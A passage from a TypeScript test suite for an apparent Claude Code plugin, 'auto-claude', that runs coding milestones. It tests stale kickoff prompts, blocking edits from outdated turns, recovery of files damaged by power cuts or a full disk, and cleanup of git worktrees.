    w.cmdExit.set(GO, 0)
    await ticks(w, 4)
    expect(w.adds.some(a => a.includes(WT2))).toBe(false)
    await turnEnd($)
    await w.clock.advance(1_200)
    expect(w.adds.at(-1)).toContain(WT2)
    await opens($, `${FRAMED}[auto-claude] A wait looks late: "sub() returns a-b"`, 'ask2')
    for (let i = 0; i < 3; i++) await $.classic.Stop(STOP)
    await meet($, w)
    await ticks(w, 6)
    expect(w.finalJobStarts).toBe(0)
    await turnEnd($)
    await ticks(w, 3)
    expect(w.finalJobStarts).toBe(1)
  })

  test('a turn the person opened holds no milestone back (1.93.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await meet($, w)
    await opens($, 'how is it going?', 'person')
    await ticks(w, 2)
    expect(w.adds.at(-1)).toContain(WT2)
  })

  test('a milestone started behind a turn that goes on is not judged at its Stop, and its kickoff opens one turn (1.85.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const kickoff1 = await startedBehind($, w)
    const checks = () => w.runs.filter(r => r.includes('unittest -q test_add')).length
    const before = checks()
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    await turnEnd($)
    expect(checks()).toBe(before)
    expect(logCount(w, 'unmet') + logCount(w, 'stale-turn')).toBe(0)
    expect(logCount(w, 'kickoff-unread')).toBe(1)
    await opens($, kickoff1, 't1')
    await meet($, w)
    await turnEnd($)
    await w.clock.advance(TICK)
    await opens($, w.prompts.at(-1)!, 't2')
    await meet($, w)
    expect(logCount(w, 'met')).toBe(2)
    expect(w.prompts.filter(p => /Milestone #[12]:/.test(p))).toHaveLength(2)
    expect(logCount(w, 'unmet') + logCount(w, 'stale-turn')).toBe(0)
  })

  test('a turn the person opens before the kickoff is read is not judged either; one they open afterwards is (1.85.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.checkExit = 1
    await opens($, 'how is it going?', 'person')
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    await turnEnd($)
    expect(logCount(w, 'unmet')).toBe(0)
    await opens($, w.prompts.at(-1)!, 't1')
    expect(String((await $.classic.Stop(STOP)).block)).toContain('Milestone not met')
    await turnEnd($)
    await opens($, 'and now?', 'person2')
    expect(String((await $.classic.Stop(STOP)).block)).toContain('Milestone not met')
    expect(logCount(w, 'kickoff-unread')).toBe(1)
  })

  test('a kickoff that never opens a turn leaves the milestone unjudged for three Stops, no longer (1.85.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await startedBehind($, w)
    w.checkExit = 1
    for (let i = 0; i < 3; i++) expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    expect(String((await $.classic.Stop(STOP)).block)).toContain('Milestone not met (failed check 1 of')
    expect(logCount(w, 'kickoff-unread')).toBe(3)
  })

  test('a wait recorded before the kickoff was read is applied at that turn\'s Stop (1.85.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.cmdExit.set('test -f /data/cache', 1)
    await startedBehind($, w)
    expect(String((await $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: 'test -f /data/cache', reason: 'the cache' } as never)).result)).toContain('Wait recorded.')
    await $.classic.Stop(STOP)
    expect(parseQueue(w.files.get(GOALS) ?? '').find(i => i.condition === 'add() returns a+b')).toMatchObject({ mark: ' ', after: 'test -f /data/cache' })
  })

  test('a turn opened by a milestone that is no longer current cannot defer the current one (1.56.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const kickoff1 = w.prompts.at(-1)!
    await $.turn.start({ text: kickoff1, turnId: 't1' } as never)
    await meet($, w)
    const kickoff2 = w.prompts.at(-1)!
    expect(kickoff2).toContain('Milestone #2: sub() returns a-b')
    await $.turn.start({ text: kickoff1, turnId: 't1-late' } as never)
    const stale = (await $.tool.call({ tool: 'mcp__auto-claude__defer_goal', reason: 'needs a decision', category: 'human-decision' } as never)) as { deny?: string }
    expect(stale.deny).toContain('Milestone #1 is no longer current')
    expect(stale.deny).toContain('#2')
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    expect(w.files.get(GOALS)).not.toMatch(/- \[!\] sub\(\) returns a-b/)
    // #2's kickoff, queued behind the late turn, opens the next one (1.85.0).
    await $.turn.start({ text: kickoff2, turnId: 't2' } as never)
    expect((await $.tool.call({ tool: 'mcp__auto-claude__defer_goal', reason: 'needs a decision', category: 'human-decision', persons_rule: 'ask me first' } as never)).deny).toBeUndefined()
  })

  // 2026-12-15: kickoffs for #110, #111 and #112 each reached the session after the driver had moved on.
  test('a kickoff that is no longer current is told so in its turn, with the current milestone; the current one is not (1.56.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const kickoff1 = w.prompts.at(-1)!
    await $.turn.start({ text: kickoff1, turnId: 't1' } as never)
    expect(JSON.stringify(await compose($))).not.toContain('no longer current')
    await meet($, w)
    const kickoff2 = w.prompts.at(-1)!
    await $.turn.start({ text: kickoff1, turnId: 't1-late' } as never)
    const stale = JSON.stringify(await compose($))
    expect(stale).toContain('Milestone #1 is no longer current')
    expect(stale).toContain('#2: sub() returns a-b')
    expect(stale).toContain(WT2)
    await $.turn.start({ text: kickoff2, turnId: 't2' } as never)
    expect(JSON.stringify(await compose($))).not.toContain('no longer current')
    // A turn without a prompt (a hook's continuation) keeps the milestone of the turn it continues.
    await $.turn.start({ text: kickoff1, turnId: 't1-later' } as never)
    await $.turn.start({ text: '', turnId: 'cont' } as never)
    expect(JSON.stringify(await compose($))).toContain('Milestone #1 is no longer current')
  })

  // claude 2.1.347 (probe, 2026-12-15): plugin prompts queued while a turn runs reach prompt.submit
  // once it ends, joined into one text, and the turn's text carries "The <plugin> plugin sent a message:".
  test('at delivery a kickoff or retry of a milestone that is no longer current is taken out, and a prompt of nothing else is dropped (1.56.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const kickoff1 = w.prompts.at(-1)!
    await $.turn.start({ text: kickoff1, turnId: 't1' } as never)
    await meet($, w)
    const kickoff2 = w.prompts.at(-1)!
    const delivered = (text: string) => $.prompt.submit({ text, origin: { kind: 'plugin', name: 'auto-claude' } } as never) as Promise<{ text?: string; drop?: string }>
    expect((await delivered(`${kickoff1}\n${kickoff2}`)).text).toBe(kickoff2)
    expect(w.prompts.at(-1)).toBe(kickoff2)
    const before = w.prompts.length
    expect((await delivered(kickoff1)).drop).toContain('#1')
    const retry1 = '[auto-claude loop] Retry 1/2 for milestone #1: add() returns a+b\nThe last checks found it unmet:\n- x'
    expect((await delivered(retry1)).drop).toContain('#1')
    expect(w.prompts.length).toBe(before)
    const continuing2 = `[auto-claude loop] Continuing (resumed).\n\n${kickoff2}`
    expect((await delivered(`${retry1}\n${continuing2}`)).text).toBe(continuing2)
    expect(w.files.get(LOG)).toContain('"event":"stale-kickoff"')
    // A person's prompt is never rewritten, whatever it quotes.
    expect((await $.prompt.submit({ text: kickoff1, origin: { kind: 'composer' } } as never) as { text?: string }).text).toBe(kickoff1)
    // The turn's text, framed by the engine, still names its milestone.
    await $.turn.start({ text: `The auto-claude plugin sent a message:\n${kickoff1}\n\nThis is how Claude Code surfaces a prompt a plugin submits between turns.`, turnId: 't1-framed' } as never)
    expect(JSON.stringify(await compose($))).toContain('Milestone #1 is no longer current')
    await $.turn.start({ text: `The auto-claude plugin sent a message:\n${continuing2}`, turnId: 't2-framed' } as never)
    expect(JSON.stringify(await compose($))).not.toContain('no longer current')
  })

  // claude-mod 2026-12-16 (logs in ~/.cache/auto-claude/problems-20261216/claude-mod/): #134 started at 07:51:48
  // inside the plan-review turn, whose Stops built and met it at 08:34:15. Its kickoff, sent at 07:51:49,
  // queued behind that turn and opened the next one at 08:34:30 with nothing current; that turn committed
  // 6749237 on goal/134 while PR #137 awaited the person at 419f074.
  const LATER = 'test -f /data/sub.ready'
  const ONE = `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] sub() returns a-b :: check: python3 -m unittest -q test_sub :: after: ${LATER}\n`
  async function metInsideLongTurn($: Engine, w: W, protect = true) {
    w.github = true
    w.cmdExit.set(LATER, 1)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, ONE)
    // The milestone starts inside a turn that is no kickoff of its own; its kickoff queues behind
    // that turn, whose Stops build and meet it once three of them were passed over (1.85.0).
    await ready($)
    await $.turn.start({ text: 'how is it going?', turnId: 'person' } as never)
    await w.clock.advance(1_200)
    const kickoff = w.prompts.at(-1)!
    expect(kickoff).toContain('Milestone #1: add() returns a+b')
    if (protect) w.nameStatus = 'M\t.github/workflows/ci.yml'
    for (let i = 0; i < 3; i++) expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    await meet($, w)
    return kickoff
  }
  const framed = (k: string) => `The auto-claude plugin sent a message:\n${k}\n\nThis is how Claude Code surfaces a prompt a plugin submits between turns.`

  test('a kickoff that reaches the session after its milestone was met, with nothing current, is told so and writes nothing in its worktree (1.67.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const kickoff = await metInsideLongTurn($, w)
    expect(w.files.get(LOG)).toContain('"event":"met"')
    expect(w.files.get(LOG)).toContain('"event":"awaiting-human"')
    // The queued kickoff opens a turn with no prompt.submit.
    await $.turn.start({ text: framed(kickoff), turnId: 'late' } as never)
    expect(w.files.get(LOG)).toContain('"event":"stale-turn"')
    const told = JSON.stringify(await compose($))
    expect(told).toContain('Milestone #1 is no longer current')
    expect(told).toContain('no milestone is being built now')
    expect(told).not.toContain("its Stop hands you the current milestone's kickoff")
    const edit = (await $.tool.call({ tool: 'Write', file_path: `${WT1}/add.py`, content: 'x' } as never)) as { deny?: string }
    expect(edit.deny).toContain('Milestone #1 is no longer current')
    const commit = (await $.tool.call({ tool: 'Bash', command: `git -C ${WT1} commit -qam fix` } as never)) as { deny?: string }
    expect(commit.deny).toContain(WT1)
    await $.classic.CwdChanged({ new_cwd: WT1 } as never)
    expect(((await $.tool.call({ tool: 'Bash', command: 'git add -A && git commit -qm fix' } as never)) as { deny?: string }).deny).toContain('no longer current')
    // A background job the stale turn started wakes the session; that turn is still the stale one.
    await $.turn.start({ text: '<task-notification>\n<task-id>b1</task-id>\n<status>completed</status>\n</task-notification>', turnId: 'bg' } as never)
    expect(((await $.tool.call({ tool: 'Bash', command: 'git add -A && git commit -qm fix' } as never)) as { deny?: string }).deny).toContain('no longer current')
    expect(((await $.tool.call({ tool: 'Write', file_path: '/tmp/notes.md', content: 'x' } as never)) as { deny?: string }).deny).toBeUndefined()
    expect(w.files.get(LOG)).toContain('"event":"denied"')
    // Reading stays open, and a turn the person opens is not stale.
    expect(((await $.tool.call({ tool: 'Bash', command: `git -C ${WT1} log --oneline -3` } as never)) as { deny?: string }).deny).toBeUndefined()
    await $.turn.start({ text: 'what is the run doing?', turnId: 'person' } as never)
    expect(JSON.stringify(await compose($))).not.toContain('no longer current')
    expect(((await $.tool.call({ tool: 'Write', file_path: `${WT1}/add.py`, content: 'x' } as never)) as { deny?: string }).deny).toBeUndefined()
  })

  // 1.91.0: a background command a met milestone left behind has nobody to report to.
  const jobEnded = (...ids: string[]) => ids.map(id => `<task-notification>\n<task-id>${id}</task-id>\n<status>completed</status>\n</task-notification>`).join('\n')
  const shell = (...ids: string[]) => ({ background_tasks: ids.map(id => ({ id, type: 'shell', status: 'running', description: id, command: 'sleep 9' })) })
  const submitted = async ($: Engine, text: string, more: object = {}) => (await $.prompt.submit({ text, origin: { kind: 'task-notification' }, ...more } as never)) as { drop?: string }

  test('a command that ends after the milestone that launched it is over opens no turn; every other one is heard (1.91.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await $.turn.start({ text: 'watch the log for me', turnId: 'person' } as never)
    await $.classic.Stop({ ...STOP, ...shell('theirs') } as never)
    await $.turn.start({ text: w.prompts.at(-1)!, turnId: 't1' } as never)
    await $.classic.Stop({ ...STOP, ...shell('theirs', 'built') } as never)
    expect((await submitted($, jobEnded('built'))).drop).toBeUndefined()
    await meet($, w)
    await turnEnd($)
    expect((await submitted($, jobEnded('theirs'))).drop).toBeUndefined()
    expect((await submitted($, jobEnded('unknown'))).drop).toBeUndefined()
    expect((await submitted($, jobEnded('built', 'theirs'))).drop).toBeUndefined()
    expect((await submitted($, jobEnded('built'), { turnId: 't9' })).drop).toBeUndefined()
    expect((await submitted($, jobEnded('built'))).drop).toContain('after its milestone was over')
    expect(w.files.get(LOG)).toContain('"event":"stale-job","jobs":["built"]')
    await cmd($, 'stop')
    expect((await submitted($, jobEnded('built'))).drop).toBeUndefined()
  })

  test('a command the run did not launch is heard, and so is one that ran before the load (1.91.0)', () => {
    const first = shellOwners(undefined, shell('before').background_tasks, 1)
    const then = shellOwners(shellOwners(first, shell('before', 'asked').background_tasks, undefined), shell('before', 'asked', 'built').background_tasks, 2)
    expect([...then]).toEqual([['before', undefined], ['asked', undefined], ['built', 2]])
    expect(endedForNobody(then, jobEnded('before'), 3)).toEqual([])
    expect(endedForNobody(then, jobEnded('asked'), 3)).toEqual([])
    expect(endedForNobody(then, jobEnded('built'), 2)).toEqual([])
    expect(endedForNobody(then, jobEnded('built'), 3)).toEqual(['built'])
    expect(endedForNobody(then, jobEnded('built'), undefined)).toEqual(['built'])
    expect(endedForNobody(undefined, jobEnded('built'), undefined)).toEqual([])
  })

  // 1.97.0: a power cut leaves files that were just written empty or cut short.
  const COPIES = '/repo/.git/auto-claude/copies'
  const HAD = '- [x] add() returns a+b :: check: python3 -m unittest -q test_add <!-- done -->\n- [ ] sub() returns a-b :: check: python3 -m unittest -q test_sub\n'
  const logLine = (e: object) => `${JSON.stringify({ ts: '2027-01-02T00:00:00Z', ...e })}\n`
  const LOGGED = logLine({ event: 'start', goal: 'add() returns a+b', branch: BR1, worktree: WT1 }) + logLine({ event: 'met', goal: 'add() returns a+b', branch: BR1 })
  async function reopened($: Engine, on: On, files: Record<string, string>, mtimes: Record<string, number> = {}, more: { run?: object; beside?: Record<string, string> } = {}) {
    const run = { on: true, phase: 'run', root: '/repo', sessionId: 'me', hint: '', round: 1, startedAt: 0, beatAt: 0, remote: 'origin', defaultBranch: 'main', ciMode: 'local', logOffset: 2, started: 1, finished: 1, worktrees: { [BR1]: WT1 }, ships: [{ goal: 'add() returns a+b', headRef: BR1, branch: BR1, state: 'merged', red: 0, since: 0 }], fixes: {}, merges: 1, held: 0, queueEmpty: false, ...more.run }
    const w = world(on, { 'auto:/repo': run, 'loop:/repo': { repoRoot: '/repo', seq: 2, retries: 0 }, 'beat:/repo': { sessionId: 'me', at: 0, process: 'p0', pid: '200 7' } })
    w.processes = { self: '100 5' }
    // Written, copied, and nothing since: what a cut leaves keeps the time it was written at.
    w.mtimes = Object.fromEntries(['goals.md', 'auto-plan.md', 'goal-loop.log'].flatMap(n => [[`/repo/.claude/${n}`, -2_000], [`${COPIES}/${n}`, -1_000]]))
    Object.assign(w.mtimes, mtimes)
    const stood: Record<string, string> = { 'goals.md': HAD, 'auto-plan.md': PLAN, 'goal-loop.log': LOGGED }
    for (const [name, text] of Object.entries(stood)) {
      w.files.set(`${COPIES}/${name}`, text)
      w.files.set(`/repo/.claude/${name}`, files[name] ?? text)
    }
    for (const [path, text] of Object.entries(more.beside ?? {})) w.files.set(path, text)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await ticks(w, 2)
    return { w, now: (name: string) => w.files.get(`/repo/.claude/${name}`) ?? '', told: w.notifies.filter(n => n.includes('last stood')) }
  }

  test('files left empty or cut short are put back as they last stood, what was left is kept aside, and the run goes on (1.97.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const { w, now, told } = await reopened($, on, { 'goals.md': HAD.slice(0, 20), 'auto-plan.md': '', 'goal-loop.log': '' })
    expect(now('goals.md')).toContain(HAD)
    expect(now('auto-plan.md')).toBe(PLAN)
    expect(now('goal-loop.log')).toContain(LOGGED)
    expect(told).toHaveLength(3)
    expect(told[0]).toContain(`${COPIES}/goals.md.damaged`)
    expect(w.files.get(`${COPIES}/goals.md.damaged`)).toBe(HAD.slice(0, 20))
    expect(w.adds.at(-1)).toContain('sub-returns-a-b')
    expect(w.notifies.some(n => n.includes('finished:'))).toBe(false)
  })

  for (const [what, text, at] of [
    ['a queue the person cut down after the run broke off', '- [ ] mul() returns a*b :: check: true\n', 10 * MIN],
    ['a queue the person emptied after the run broke off', '', 10 * MIN],
    ['a line the person changed just before', HAD.replace('sub() returns a-b', 'sub() returns b-a'), 0],
  ] as const) {
    test(`${what}: left as it is (1.97.0)`, { timeoutMs: 60_000 }, async ($, on) => {
      const r = await reopened($, on, { 'goals.md': text }, { [GOALS]: at })
      expect(r.now('goals.md')).toBe(text)
      expect(r.told).toHaveLength(0)
    })
  }

  for (const [what, name, text] of [
    ['the queue emptied', 'goals.md', ''],
    ['the plan cut down in the middle of a line', 'auto-plan.md', PLAN.slice(0, PLAN.indexOf('Deploy:') + 9)],
    ['the log emptied', 'goal-loop.log', ''],
    ['its last line taken out of the log', 'goal-loop.log', LOGGED.slice(0, LOGGED.indexOf('\n') + 1)],
  ] as const) {
    test(`${what} by hand in the seconds around the break is told and not undone (1.97.0)`, { timeoutMs: 60_000, options: { planReviewMerges: 0, planReviewHours: 0 } }, async ($, on) => {
      const { now, told } = await reopened($, on, { [name]: text }, { [`/repo/.claude/${name}`]: 1_000 })
      if (name === 'goal-loop.log') expect(now(name)).not.toContain('"event":"met"')
      else expect(now(name)).toBe(text)
      expect(told).toHaveLength(1)
      expect(told[0]).toContain('it is left as it is')
    })
  }

  const SECOND = { started: 2, finished: 1, worktrees: { [BR1]: WT1, [BR2]: WT2 }, continues: false }
  const BOTH = `${HAD.replace('- [ ] sub()', '- [x] sub()').trimEnd()} <!-- done 2027-01-02T00:00:00Z ${BR2}, 0 failed checks -->\n`

  test('a milestone whose end the log lost lands by its mark in goals.md, once, and no repair is opened (1.97.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const { w, now } = await reopened($, on, { 'goals.md': BOTH, 'goal-loop.log': '' }, { [GOALS]: 1_000, [LOG]: 1_000 }, { run: SECOND })
    await ticks(w, 3)
    expect(now('goal-loop.log').split('"event":"met"')).toHaveLength(2)
    expect(w.pushes.filter(p => p.includes('HEAD:main') && p.includes(WT2))).toHaveLength(1)
    expect(now('goals.md')).not.toContain('The cause of')
    expect(w.notifies.some(n => n.includes('finished:') || n.includes('the final check passed'))).toBe(true)
  })

  test('a milestone whose start the log lost, with its line still open, is built again (1.97.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const { w } = await reopened($, on, { 'goal-loop.log': '' }, { [LOG]: 1_000 }, { run: SECOND })
    await ticks(w, 2)
    expect(w.adds.at(-1)).toContain('sub-returns-a-b')
  })

  test('a cut in the middle of a write of the run\'s own finds the copy that was made before it (1.97.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const { now, told } = await reopened($, on, { 'goals.md': '' }, { [GOALS]: 1_000, [`${COPIES}/goals.md.writing`]: 990 }, { run: SECOND, beside: { [`${COPIES}/goals.md.writing`]: BOTH } })
    expect(now('goals.md')).toBe(BOTH)
    expect(told).toHaveLength(1)
    expect(told[0]).toContain('is put back')
  })

  test('a log the person cleared long after the break stays cleared, though the driver writes into it as it loads (1.97.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const { now, told } = await reopened($, on, { 'goal-loop.log': '' }, { [LOG]: 10 * MIN })
    expect(now('goal-loop.log')).not.toContain('"event":"met"')
    expect(told).toHaveLength(0)
  })

  test('an edit of the plan or the queue is copied as soon as the tool call is done (1.97.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await $.prompt.submit({ text: 'use 64', origin: { kind: 'composer' } } as never)
    await $.turn.start({ text: 'use 64', turnId: 'person' } as never)
    w.files.set('/repo/.claude/auto-plan.md', `${PLAN}- 64\n`)
    await $.tool.call({ tool: 'Bash', command: 'cat .claude/auto-plan.md' } as never)
    expect(w.files.get(`${COPIES}/auto-plan.md`)).toBe(`${PLAN}- 64\n`)
  })

  test('a file that was not written since it was copied lost its last lines to the cut, and gets them back (1.97.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const { now, told } = await reopened($, on, { 'goals.md': HAD.slice(0, HAD.indexOf('\n') + 1) })
    expect(now('goals.md')).toContain(HAD)
    expect(told).toHaveLength(1)
  })

  test('pending lines that the person may have taken out, or a cut may have, are left out and asked about in a plan review before the run ends (1.97.0)', { timeoutMs: 60_000, options: { planReviewMerges: 0, planReviewHours: 0 } }, async ($, on) => {
    const kept = HAD.slice(0, HAD.indexOf('\n') + 1)
    const { w, now, told } = await reopened($, on, { 'goals.md': kept }, { [GOALS]: 0 })
    await ticks(w, 6)
    expect(now('goals.md')).toBe(kept)
    expect(told).toHaveLength(1)
    expect(told[0]).toContain(`it is left as it is (as it stood: ${COPIES}/goals.md); a plan review looks at the 1 pending line(s) that are gone`)
    const asked = w.prompts.filter(p => p.includes('[auto-claude] Plan review'))
    expect(asked).toHaveLength(1)
    expect(asked[0]).toContain('> - [ ] sub() returns a-b :: check: python3 -m unittest -q test_sub')
    expect(w.notifies.some(n => n.includes('finished:'))).toBe(false)
    expect(String((await ready($)).result)).toContain('Plan review accepted')
    await ticks(w, 4)
    expect(w.notifies.some(n => n.includes('the final check passed after 1 round(s)'))).toBe(true)
    expect(w.prompts.filter(p => p.includes('[auto-claude] Plan review'))).toHaveLength(1)
  })

  test('a run that goes on copies each change to the disk, a milestone\'s end at once, and a queue the person empties meanwhile stays empty (1.97.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await ticks(w, 1)
    expect(w.files.get(`${COPIES}/goals.md`)).toBe(QUEUE)
    expect(w.files.get(`${COPIES}/auto-plan.md`)).toBe(PLAN)
    w.verdicts.push('{"clauses": [{"clause": "the goal", "evidence": "tests pass", "met": true}], "met": true, "reason": "tests pass"}')
    await $.classic.Stop(STOP)
    expect(w.files.get(`${COPIES}/goals.md`)).toContain('- [x] add() returns a+b')
    expect(w.files.get(`${COPIES}/goal-loop.log`)).toContain('"event":"met"')
    w.files.set(GOALS, '')
    await ticks(w, 2)
    expect(w.files.get(GOALS)).toBe('')
    expect(w.files.get(`${COPIES}/goals.md`)).toBe('')
    const synced = w.runs.findIndex(r => r.startsWith('sync ') && r.includes('copies/goals.md.new'))
    expect(synced).toBeGreaterThanOrEqual(0)
    expect(w.runs.slice(synced + 1).some(r => r.startsWith('mv -f') && r.includes('copies/goals.md.new'))).toBe(true)
  })

  test('what counts as damage, and a log made whole again (1.97.0)', () => {
    const copy = 'one\ntwo\nthree\n'
    const got = ['', 'on', 'one\ntw', 'one\n', 'one\n\0\0', copy, 'one\n2\nthree\n', `${copy}four\n`, 'x'].map(now => [damageTo(copy, now, true), damageTo(copy, now, false)])
    const cut = ['damaged', 'unclear'], same = ['whole', 'whole']
    expect(got).toEqual([cut, cut, cut, cut, ['damaged', 'damaged'], same, same, same, ['unclear', 'unclear']])
    expect(damageTo('', '', true)).toBe('whole')
    const [a, b, c] = ['{"n":1}', '{"n":2}', '{"n":3}']
    expect(wholeLog(`${a}\n${b}\n`, '')).toBe(`${a}\n${b}\n`)
    expect(wholeLog(`${a}\n${b}\n`, `${a}\n{"n"${c}\n${c}\n`)).toBe(`${a}\n${b}\n${c}\n`)
    expect(wholeLog(`${a}\n${b}\n`, `${b}\n${c}\n`)).toBe(`${b}\n${c}\n`)
  })

  // 1.96.0: a full disk, a quota that is used up.
  const unwritten = (w: W) => w.store.get('unwritten:/repo') as object | null | undefined

  test('a milestone that ends while nothing can be written is marked, logged and landed once writing works again; nothing starts meanwhile, and the person is told once (1.96.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.diskFull = true
    expect((await meet($, w)).block).toBeUndefined()
    await ticks(w, 6)
    expect(w.files.get(GOALS)).toContain('- [ ] add() returns a+b')
    expect(logCount(w, 'met')).toBe(0)
    expect(w.adds).toHaveLength(1)
    expect(w.pushes).toHaveLength(0)
    expect(w.notifies.filter(n => n.includes('nothing can be written in /repo/.claude') && n.includes('ENOSPC'))).toHaveLength(1)
    w.diskFull = false
    await ticks(w, 2)
    expect(w.files.get(GOALS)).toMatch(/- \[x\] add\(\) returns a\+b .*<!-- done .* goal\/01-add-returns-a-b/)
    expect(logCount(w, 'met')).toBe(1)
    expect(w.pushes.some(p => p.includes('HEAD:main'))).toBe(true)
    expect(w.adds).toHaveLength(2)
    expect(w.adds.at(-1)).toContain(WT2)
    expect(w.notifies.filter(n => n.includes('works again: the run goes on, and what it had to record is written (2 file(s))'))).toHaveLength(1)
    expect(unwritten(w)).toBeNull()
  })

  test('what could not be written outlives the session: the one that is opened again writes it and lands the milestone (1.96.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const run = { on: true, phase: 'run', root: '/repo', sessionId: 'me', hint: '', round: 1, startedAt: 0, beatAt: 0, remote: 'origin', defaultBranch: 'main', ciMode: 'local', logOffset: 0, started: 0, finished: 0, worktrees: {}, ships: [], fixes: {}, merges: 0, held: 0, queueEmpty: false }
    const event = (e: object) => `${JSON.stringify({ ts: '2027-01-02T00:00:00Z', goal: 'add() returns a+b', branch: BR1, ...e })}\n`
    const began = event({ event: 'start', worktree: WT1 })
    const marked = QUEUE.replace('- [ ] add()', '- [x] add()')
    const w = world(on, { 'auto:/repo': run, 'loop:/repo': { repoRoot: '/repo', seq: 1, retries: 0 }, 'unwritten:/repo': { [GOALS]: { base: QUEUE, text: marked }, [LOG]: { base: began, text: `${began}${event({ event: 'met' })}` } } })
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE)
    w.files.set(LOG, began)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await ticks(w, 3)
    expect(w.files.get(GOALS)).toContain('- [x] add() returns a+b')
    expect(logCount(w, 'met')).toBe(1)
    expect(w.pushes.some(p => p.includes('HEAD:main'))).toBe(true)
    expect(w.adds.at(-1)).toContain('sub-returns-a-b')
    expect(unwritten(w)).toBeNull()
  })

  test('a start that could not be logged is logged later, and a wait recorded meanwhile stands (1.96.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    const GO = 'test -f /data/go'
    w.cmdExit.set(GO, 1)
    w.onAdd = () => w.unwritable.add(LOG)
    await planned($, w)
    expect(w.adds).toHaveLength(1)
    expect(logCount(w, 'start')).toBe(0)
    w.onAdd = undefined
    w.unwritable.delete(LOG)
    await ticks(w, 1)
    expect(logCount(w, 'start')).toBe(1)
    w.diskFull = true
    expect(String((await $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: GO, reason: 'the cache' } as never)).result)).toContain('Wait recorded')
    await $.classic.Stop(STOP)
    w.diskFull = false
    await ticks(w, 2)
    expect(parseQueue(w.files.get(GOALS)!)[0]).toMatchObject({ mark: ' ', condition: 'add() returns a+b', after: GO })
    expect(logCount(w, 'waiting')).toBe(1)
    expect(w.adds.at(-1)).toContain(WT2)
  })

  test('what was written meanwhile by someone else stands beside what the run kept (1.96.0)', () => {
    const base = '- [ ] a :: check: t\n- [ ] b :: check: t\n', text = '- [x] a :: check: t <!-- done -->\n- [ ] b :: check: t\n'
    expect(mergeQueue(base, { base, text })).toBe(text)
    for (const cut of ['', '- [ ] a', text.slice(0, 20)]) expect(mergeQueue(cut, { base, text })).toBe(text)
    expect(mergeQueue('- [ ] b2 :: check: u\r\n- [ ] a :: check: t\r\n', { base, text })).toBe('- [ ] b2 :: check: u\r\n- [x] a :: check: t <!-- done -->\r\n')
    expect(mergeQueue('- [!] a :: check: t\n', { base, text })).toBe('- [!] a :: check: t\n')
    expect(mergeLog('1\n2\n9\n', { base: '1\n2\n', text: '1\n2\n3\n' })).toBe('1\n2\n9\n3\n')
    for (const cut of ['', '1\n', '1\n2\n']) expect(mergeLog(cut, { base: '1\n2\n', text: '1\n2\n3\n' })).toBe('1\n2\n3\n')
    expect(mergeLog('1\n2\n3\n9\n', { base: '1\n2\n', text: '1\n2\n3\n' })).toBe('1\n2\n3\n9\n')
  })

  // 1.94.0: Claude Code runs no command while the folder its shell stands in is gone.
  const removed = (w: W) => w.runs.filter(r => /worktree remove \/repo\/worktrees\/goal-/.test(r)).map(r => r.split(' ').at(-1))
  const stand = ($: Engine, at: string) => $.classic.CwdChanged({ new_cwd: at } as never)

  test('the folder of a landed milestone stays while the shell stands in it or below it, and goes at the next tick after it left (1.94.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await stand($, `${WT1}/src`)
    await meet($, w)
    await ticks(w, 3)
    expect(w.adds.at(-1)).toContain(WT2)
    expect(removed(w)).toEqual([])
    await stand($, `${WT1}-beside`)
    await ticks(w, 2)
    expect(removed(w)).toEqual([WT1])
  })

  test('no landed folder is left when the run ends, wherever the shell stands, and each is removed once (1.94.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await stand($, WT1)
    await meet($, w)
    await ticks(w, 2)
    await stand($, WT2)
    await meet($, w)
    await ticks(w, 4)
    expect(w.notifies.at(-1)).toContain('finished: the final check passed')
    expect(removed(w)).toEqual([WT1, WT2])
  })

  test('a landed folder with uncommitted changes stays as before: git refuses it, nothing forces it, and it is not tried again (1.94.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    w.keepsFolders = true
    await planned($, w)
    await stand($, WT1)
    await meet($, w)
    await ticks(w, 2)
    expect(removed(w)).toEqual([])
    await stand($, WT2)
    await ticks(w, 3)
    expect(removed(w)).toEqual([WT1])
